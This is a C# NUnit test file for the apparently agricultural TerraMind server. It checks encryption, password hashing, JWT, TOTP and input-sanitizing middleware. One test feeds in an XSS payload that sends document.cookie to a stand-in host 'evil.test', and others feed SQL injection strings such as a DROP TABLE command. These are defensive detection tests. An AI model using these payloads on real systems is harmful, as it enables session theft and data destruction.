using System.Security.Cryptography;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.Logging.Abstractions;
using NUnit.Framework;
using TerraMind.Server.Domain.Entities;
using TerraMind.Server.Infrastructure.Observability;
using TerraMind.Server.Infrastructure.Security;

namespace TerraMind.Tests;

[TestFixture]
public sealed class SecurityAndCryptoTests
{
    [Test]
    public void AesGcmEncryption_RoundTripsAndProducesUniqueNonces()
    {
        var svc = new AesGcmEncryptionService("TerraMind-UnitTest-AES256-GCM-MasterSecret-2026!!");
        const string sensitive = "Farmer Plot #A-44: Saline patch near canal headworks, phone +92-300-1234567";

        var c1 = svc.Encrypt(sensitive)!;
        var c2 = svc.Encrypt(sensitive)!;

        Assert.That(c1, Does.StartWith("v1:"));
        Assert.That(c1, Is.Not.EqualTo(sensitive));
        Assert.That(c1, Is.Not.EqualTo(c2), "Random 96-bit CSPRNG nonces must yield distinct ciphertexts");
        Assert.That(svc.Decrypt(c1), Is.EqualTo(sensitive));
        Assert.That(svc.Decrypt(c2), Is.EqualTo(sensitive));
    }

    [Test]
    public void AesGcmEncryption_DetectsCiphertextTamperingAndWrongKey()
    {
        var svc1 = new AesGcmEncryptionService("MasterKey-Alpha-2026!!");
        var svc2 = new AesGcmEncryptionService("MasterKey-Beta-2026!!");

        var encrypted = svc1.Encrypt("Confidential soil research record")!;
        Assert.Throws<AuthenticationTagMismatchException>(() => svc2.Decrypt(encrypted));

        // Flip a byte inside the ciphertext payload
        var rawBytes = Convert.FromBase64String(encrypted[3..]);
        rawBytes[^1] ^= 0xFF;
        var tampered = "v1:" + Convert.ToBase64String(rawBytes);

        Assert.Throws<AuthenticationTagMismatchException>(() => svc1.Decrypt(tampered));
    }

    [Test]
    public void AesGcmEncryption_SupportsKeyRotation_DecryptsPreviousKeyAndRejectsUnknownKey()
    {
        const string oldKey = "Legacy-Key-Before-Rotation-2026!";
        const string newKey = "Rotated-New-Enterprise-Master-Key-2026!!";
        const string unknownKey = "Unrelated-Third-Party-Key-2026!";

        var oldSvc = new AesGcmEncryptionService(oldKey);
        var oldCipher = oldSvc.Encrypt("Existing user TOTP secret + phone")!;

        var rotatedConfig = new ConfigurationBuilder()
            .AddInMemoryCollection(new Dictionary<string, string?>
            {
                ["Security:EncryptionKey"] = newKey,
                ["Security:PreviousEncryptionKeys:0"] = oldKey
            })
            .Build();
        var rotatedSvc = new AesGcmEncryptionService(rotatedConfig);

        // Must seamlessly decrypt data encrypted under the previous key
        Assert.That(rotatedSvc.Decrypt(oldCipher), Is.EqualTo("Existing user TOTP secret + phone"));

        // New writes must use the new primary key (old key cannot decrypt them)
        var newCipher = rotatedSvc.Encrypt("Fresh encrypted record")!;
        Assert.That(rotatedSvc.Decrypt(newCipher), Is.EqualTo("Fresh encrypted record"));
        Assert.Throws<AuthenticationTagMismatchException>(() => oldSvc.Decrypt(newCipher));

        // Unknown/unregistered keys must still fail authentication
        var unknownCipher = new AesGcmEncryptionService(unknownKey).Encrypt("Unknown origin")!;
        Assert.Throws<AuthenticationTagMismatchException>(() => rotatedSvc.Decrypt(unknownCipher));
    }

    [Test]
    public void PasswordHashing_Pbkdf2Sha512_SaltsAndVerifiesCorrectly()
    {
        var hasher = new PasswordHashingService();
        const string pw = "TerraMind@2026!Strong";

        var h1 = hasher.HashPassword(pw);
        var h2 = hasher.HashPassword(pw);

        Assert.That(h1, Does.StartWith("PBKDF2-SHA512$310000$"));
        Assert.That(h1, Is.Not.EqualTo(h2));
        Assert.That(hasher.VerifyPassword(pw, h1), Is.True);
        Assert.That(hasher.VerifyPassword(pw, h2), Is.True);
        Assert.That(hasher.VerifyPassword("WrongPassword!1", h1), Is.False);
        Assert.That(hasher.VerifyPassword(pw, "corrupted$hash"), Is.False);
    }

    [Test]
    public void JwtTokenService_IssuesValidHs512TokenAndRejectsTamperedToken()
    {
        var cfg = new ConfigurationBuilder()
            .AddInMemoryCollection(new Dictionary<string, string?>
            {
                ["Jwt:Issuer"] = "https://terramind.test",
                ["Jwt:Audience"] = "https://terramind.test/api",
                ["Jwt:SigningKey"] = "SuperLongUnitTestSigningKeyForHMACSHA512SecurityValidation2026!!!!!!!!",
                ["Jwt:AccessTokenMinutes"] = "15"
            })
            .Build();

        var jwt = new JwtTokenService(cfg);
        var user = new ApplicationUser
        {
            Id = Guid.NewGuid(),
            FullName = "Dr. Amna Rehman",
            Email = "amna@terramind.ai",
            Role = "Admin",
            AuthProvider = "Local"
        };

        var pair = jwt.GenerateTokenPair(user);
        Assert.That(pair.AccessToken, Is.Not.Empty);
        Assert.That(pair.RawRefreshToken.Length, Is.GreaterThanOrEqualTo(64));
        Assert.That(pair.RefreshTokenHash, Is.EqualTo(jwt.HashRefreshToken(pair.RawRefreshToken)));

        var principal = jwt.ValidateAccessToken(pair.AccessToken);
        Assert.That(principal, Is.Not.Null);
        Assert.That(principal!.IsInRole("Admin"), Is.True);

        // Counter-verify tampered signature is rejected
        var parts = pair.AccessToken.Split('.');
        var tampered = $"{parts[0]}.{parts[1]}.invalid_signature_bytes";
        Assert.That(jwt.ValidateAccessToken(tampered), Is.Null);
    }

    [Test]
    public void InputSanitizer_NeutralizesXssAndDetectsSqlInjection()
    {
        var xss = "<script>fetch('https://evil.test?c='+document.cookie)</script>Safe Soil Note<img src=x onerror=alert(1)>";
        Assert.That(InputSanitizer.ContainsXssPayload(xss), Is.True);

        var clean = InputSanitizer.SanitizePlainText(xss);
        Assert.That(clean, Does.Not.Contain("<script"));
        Assert.That(clean, Does.Not.Contain("onerror"));
        Assert.That(clean, Does.Contain("Safe Soil Note"));

        Assert.That(InputSanitizer.ContainsSqlInjectionSignature("1; DROP TABLE Users --"), Is.True);
        Assert.That(InputSanitizer.ContainsSqlInjectionSignature("' OR '1'='1"), Is.True);
        Assert.That(InputSanitizer.ContainsSqlInjectionSignature("UNION SELECT password FROM users"), Is.True);
        Assert.That(InputSanitizer.ContainsSqlInjectionSignature("Alluvial clay loam pH 6.7 EC 1.2 dS/m"), Is.False);
    }

    [Test]
    public async Task SecurityHeadersMiddleware_BlocksSqlInjectionAndXssProbes()
    {
        var middleware = new SecurityHeadersMiddleware(
            _ => Task.CompletedTask,
            NullLogger<SecurityHeadersMiddleware>.Instance);

        // Malicious SQLi query string -> 400 Bad Request
        var sqliCtx = new DefaultHttpContext();
        sqliCtx.Request.Path = "/api/v1/soil-samples";
        sqliCtx.Request.QueryString = new QueryString("?search=rice' OR '1'='1");
        sqliCtx.Response.Body = new MemoryStream();

        await middleware.InvokeAsync(sqliCtx);
        Assert.That(sqliCtx.Response.StatusCode, Is.EqualTo(StatusCodes.Status400BadRequest));

        // Malicious XSS query string -> 400 Bad Request
        var xssCtx = new DefaultHttpContext();
        xssCtx.Request.Path = "/api/v1/soil-samples";
        xssCtx.Request.QueryString = new QueryString("?search=<script>alert(1)</script>");
        xssCtx.Response.Body = new MemoryStream();

        await middleware.InvokeAsync(xssCtx);
        Assert.That(xssCtx.Response.StatusCode, Is.EqualTo(StatusCodes.Status400BadRequest));

        // Benign query string passes cleanly -> 200 OK
        var okCtx = new DefaultHttpContext();
        okCtx.Request.Path = "/api/v1/soil-samples";
        okCtx.Request.QueryString = new QueryString("?search=rice&season=Kharif");
        await middleware.InvokeAsync(okCtx);
        Assert.That(okCtx.Response.StatusCode, Is.EqualTo(StatusCodes.Status200OK));
    }

    [Test]
    public void TotpTwoFactorService_GeneratesAndVerifiesRfc6238Codes()
    {
        var totp = new TotpTwoFactorService();
        var secret = totp.GenerateBase32Secret();
        Assert.That(secret.Length, Is.GreaterThanOrEqualTo(32));

        var uri = totp.BuildOtpAuthUri("agronomist@terramind.ai", secret);
        Assert.That(uri, Does.StartWith("otpauth://totp/TerraMind"));
        Assert.That(uri, Does.Contain(secret));

        var now = DateTimeOffset.UtcNow;
        var validCode = totp.ComputeCode(secret, now);
        Assert.That(validCode.Length, Is.EqualTo(6));
        Assert.That(totp.VerifyCode(secret, validCode, now), Is.True);
        Assert.That(totp.VerifyCode(secret, validCode, now.AddSeconds(25)), Is.True);
        Assert.That(totp.VerifyCode(secret, "000000", now), Is.False);
        Assert.That(totp.VerifyCode(secret, "abcdef", now), Is.False);
    }

    [Test]
    public async Task ObservabilityMiddleware_RecordsPrometheusMetricsAndCorrelationId()
    {
        var store = new TelemetryMetricsStore();
        var middleware = new ObservabilityMiddleware(_ => Task.CompletedTask, store);
        var ctx = new DefaultHttpContext();
        ctx.Request.Headers["X-Correlation-ID"] = "trace-12345";

        await middleware.InvokeAsync(ctx);
        var prom = store.RenderPrometheusText();

        Assert.That(ctx.Items["CorrelationId"], Is.EqualTo("trace-12345"));
        Assert.That(prom, Does.Contain("terramind_server_requests_total 1"));
        Assert.That(prom, Does.Contain("terramind_server_errors_total 0"));
    }
}
